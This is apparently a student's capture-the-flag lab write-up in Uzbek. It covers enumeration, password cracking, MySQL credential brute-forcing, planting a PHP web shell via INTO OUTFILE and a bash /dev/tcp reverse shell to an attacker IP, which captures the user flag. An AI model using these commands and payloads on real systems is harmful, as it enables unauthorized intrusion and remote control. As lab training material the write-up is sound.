# Machine-2 (Jalolov Javohir)

| Target IP-Address: | 10.15.1.59 |
| --- | --- |
| Operation System: | Ubuntu |
| Web-Application and version: | Apache httpd 2.4.52 ((Ubuntu)) |
| Open ports: | 21,22,80,3306 |

# Found flags

- User Flag
    
    ```bash
    Red1{3a37bf4ff5938162c0d05dc6684956dd}
    ```
    
- Root Flag

# Report:

# Enumeration

nmap scanning:

```bash
└─# cat nmap.txt                       
# Nmap 7.95 scan initiated Sat Dec 13 02:35:22 2025 as: /usr/lib/nmap/nmap -sVC -o nmap.txt 10.15.1.59
Nmap scan report for 10.15.1.59
Host is up (0.067s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     Pure-FTPd
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 12:11:5a:43:c1:43:01:78:76:63:09:96:68:3b:f0:16 (ECDSA)
|_  256 a0:c0:8a:46:fe:19:5b:96:73:e9:4e:0c:3a:75:e2:e1 (ED25519)
80/tcp   open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
3306/tcp open  mysql   MariaDB 5.5.5-10.6.22
| mysql-info: 
|   Protocol: 10
|   Version: 5.5.5-10.6.22-MariaDB-0ubuntu0.22.04.1
|   Thread ID: 6
|   Capabilities flags: 63486
|   Some Capabilities: LongColumnFlag, ConnectWithDatabase, SupportsCompression, InteractiveClient, SupportsLoadDataLocal, Support41Auth, Speaks41ProtocolOld, SupportsTransactions, IgnoreSigpipes, FoundRows, IgnoreSpaceBeforeParenthesis, Speaks41ProtocolNew, DontAllowDatabaseTableColumn, ODBCClient, SupportsAuthPlugins, SupportsMultipleResults, SupportsMultipleStatments
|   Status: Autocommit
|   Salt: D*AJ0Nx48]I9~3!G%~q9
|_  Auth Plugin Name: mysql_native_password
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

80-port:

Oddiy default page:

![image.png](Machine-2%20(Jalolov%20Javohir)/image.png)

gobuster — Directory Brute Force:

```bash
gobuster dir -u http://10.15.1.59/  -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.15.1.59/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.hta                 (Status: 403) [Size: 275]
/.htpasswd            (Status: 403) [Size: 275]
/.htaccess            (Status: 403) [Size: 275]
/index.html           (Status: 200) [Size: 10671]
/info.php             (Status: 200) [Size: 80947]
/server-status        (Status: 403) [Size: 275]
Progress: 4746 / 4746 (100.00%)
===============================================================
Finished
===============================================================
                                  
```

![image.png](Machine-2%20(Jalolov%20Javohir)/image%201.png)

Endi esa ftp yani 21-port:

Ftpda default ftp : ftp login parol kirish mavjud ekan:

![Screenshot 2025-12-14 020143.png](Machine-2%20(Jalolov%20Javohir)/Screenshot_2025-12-14_020143.png)

![image.png](Machine-2%20(Jalolov%20Javohir)/image%202.png)

![image.png](Machine-2%20(Jalolov%20Javohir)/image%203.png)

![image.png](Machine-2%20(Jalolov%20Javohir)/image%204.png)

attack.pdf fayli parol bilan himoyalangann ekan.

pdf parol hashini olish:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%205.png)

endi hashni crack qilish uchun hash boshidagi ‘attack.pdf:’ shu qismni olib tashlaymiz keyin hashni crack qilamiz undan avval esa hashcatga kerakli mode tanlaymiz:

pdf versiyasi:

```bash
head -n 1 attack.pdf

%PDF-1.6
```

endi esa %PDF-1.6 ga mos mode tanlaymiz:

| Mode: | Pdf versiyasi: |
| --- | --- |
| **10400** | PDF 1.1 – 1.3 (40-bit RC4) |
| **10500** | **PDF 1.4 – 1.6 (128-bit RC4)** |
| **10600** | PDF 1.7 Level 3 (AES‑128) |
| **10700** | PDF 1.7 Level 8 (AES‑256) |

Bizga mos rejim 10500 ekan

```bash
hashcat -m 10500 -a 0 pdf.hash /usr/share/wordlists/rockyou.txt -w 3

hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
Host memory allocated for this attack: 514 MB (2126 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$pdf$4*4*128*-1324*1*16*4fc3239c818e3267a604a65899c0361c*32*379d7189d77af7ee597e5ec82
9fdc3db00000000000000000000000000000000*32*25e38b3a042e506d1d9186a53b1841069389236809
5210ac2ab54f9620c9e8d4:aurora1

#Demak parol: aurora1
```

pdf paroli aurora1 ekan.

Va pdfda shunday malumot bor ekan:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%206.png)

Bu yerda 01878232a94631617a2629285f97f328 hash va hashni crack qilish uchun bir nechta wordlist tuzish uchun ehtimoliy so’zlar va parol siyosati ko’rsatilgan va biz wordlist va rules tuzishimiz kerak va har bir chiqish kamida 12ta belgi, bitta katta harf vs raqam.

```bash
cat hash.txt     
01878232a94631617a2629285f97f328

cat wordlist.txt 
sarah
thompson
sarahthompson
saraht
thompson90
innovatech
innovatechcorp
seattle
washington
parrot
coffee
roastery
espresso
hiking
pacificnorthwest
photography
australis
travel

cat hash.rules  

c
u
l
$1$9$9$0
$2$0$1$5
$0$6$1$5
^S^E^A
^I^T 
$!
$@
$#
$_
$.
$0
$7
s@ 
a@ 
o0 
i1  
e3 
$P$N$W 
$C$o$f$f$e$e
$J$a$k$e
$P$o$l$l$y
$X$Y
```

va hash crack qilish:

```bash
hashcat -m 0 -a 0 hash.txt wordlist.txt -r hash.rules -w 3

hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12450H, 1758/3517 MB (512 MB allocatable), 8MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

INFO: All hashes found as potfile and/or empty entries! Use --show to display them.

hashcat -m 0 hash.txt --show

01878232a94631617a2629285f97f328:Australis1990!
```

Demak pdf ichidan topilgan narsa hozircha faqat parol:

Australis1990!

# Exploitation

Bizda parol — “Australis1990!” borligini hisobga olsak endi usernameni topishimiz kerak.

Agar nmap natijasidagi 3306-portga nazar tashlasak:

```bash
3306/tcp open  mysql   MariaDB 5.5.5-10.6.22
| mysql-info: 
|   Protocol: 10
|   Version: 5.5.5-10.6.22-MariaDB-0ubuntu0.22.04.1
|   Thread ID: 6
|   Capabilities flags: 63486
|   Some Capabilities: LongColumnFlag, ConnectWithDatabase, SupportsCompression, InteractiveClient, SupportsLoadDataLocal, Support41Auth, Speaks41ProtocolOld, SupportsTransactions, IgnoreSigpipes, FoundRows, IgnoreSpaceBeforeParenthesis, Speaks41ProtocolNew, DontAllowDatabaseTableColumn, ODBCClient, SupportsAuthPlugins, SupportsMultipleResults, SupportsMultipleStatments
|   Status: Autocommit
|   Salt: D*AJ0Nx48]I9~3!G%~q9
|_  Auth Plugin Name: mysql_native_password
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

 mysql_native_password nmap natijasiga ko’ra default auth mavjudga o’xshaydi

Biz user.txt  va passwd.txt faylimizni yaratamiz:

```bash
#Default username:
cat user.txt                                          
root
admin
mysql
dbuser
toor

cat passwd.txt
Australis1990!
```

Endi esa hydra:

```bash
hydra -L user.txt -P passwd.txt -s3306 mysql://10.15.1.59 
Hydra v9.6 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2025-12-13 15:44:36
[INFO] Reduced number of tasks to 4 (mysql does not like many parallel connections)
[WARNING] Restorefile (you have 10 seconds to abort... (use option -I to skip waiting)) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 4 tasks per 1 server, overall 4 tasks, 6 login tries (l:6/p:1), ~2 tries per task
[DATA] attacking mysql://10.15.1.59:3306/
[3306][mysql] host: 10.15.1.59   login: root   password: Australis1990!
[3306][mysql] host: 10.15.1.59   password: Australis1990!
1 of 1 target successfully completed, 2 valid passwords found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2025-12-13 15:44:46

```

credentials: root :  Australis1990!

Endi esa mysqlga ulanishimiz mumkin:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%207.png)

Mysqlda root ekanligimiz hisobiga fayl o’qish imkoniyatimiz bor:

```bash
MariaDB [performance_schema]> SELECT LOAD_FILE('/etc/passwd');
+-----------------------------------------------------------------------------------------------------------------------------
| root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
messagebus:x:100:102::/nonexistent:/usr/sbin/nologin
syslog:x:101:103::/home/syslog:/usr/sbin/nologin
postfix:x:102:109::/var/spool/postfix:/usr/sbin/nologin
_apt:x:103:65534::/nonexistent:/usr/sbin/nologin
sshd:x:104:65534::/run/sshd:/usr/sbin/nologin
systemd-network:x:105:113:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:106:114:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:107:115:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
uuidd:x:108:116::/run/uuidd:/usr/sbin/nologin
tcpdump:x:109:117::/nonexistent:/usr/sbin/nologin
mysql:x:111:119:MySQL Server,,,:/nonexistent:/bin/false
ftpsystem:x:1000:1000::/srv/ftp:/bin/bash
```

Fayl yaratish:

```bash
MariaDB [performance_schema]> SELECT '<?php system($_GET["cmd"]); ?>'
    -> INTO OUTFILE '/var/www/html/shell.php';
Query OK, 1 row affected (0.071 sec)
```

Biz bu yerda urlda kod bajarish uchun shell.php nomli php zararli faylni 80-portda ishlayotgan Apache joylashgan pathga joyladik.

Endi buni ishlashin tekshiramiz:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%208.png)

Muvaffaqiyatli ishladi:

 Endi biz Kali mashinamizdan Listener ochamiz va Reverse shell olishga harakat qilamiz:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%209.png)

Reverse shell uchun Url-Command :

```bash
http://10.15.1.59/shell.php?cmd=bash+-c+%27bash+-i+%3E%26+/dev/tcp/10.8.0.229/4444+0%3E%261%27
```

![image.png](Machine-2%20(Jalolov%20Javohir)/image%2010.png)

Va reverse shell keldi:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%2011.png)

![image.png](Machine-2%20(Jalolov%20Javohir)/image%2012.png)

![image.png](Machine-2%20(Jalolov%20Javohir)/image%2013.png)

Va local.txt yani user flag:

```bash
cat local.txt
Red1{3a37bf4ff5938162c0d05dc6684956dd}
```

# Privilege Escalation

Endi root huquqini olish:

![image.png](Machine-2%20(Jalolov%20Javohir)/image%2014.png)

sudo -l da ham suid da ham root olish zaifligi mavjud emas!!!!

Root huquqi olinmadi?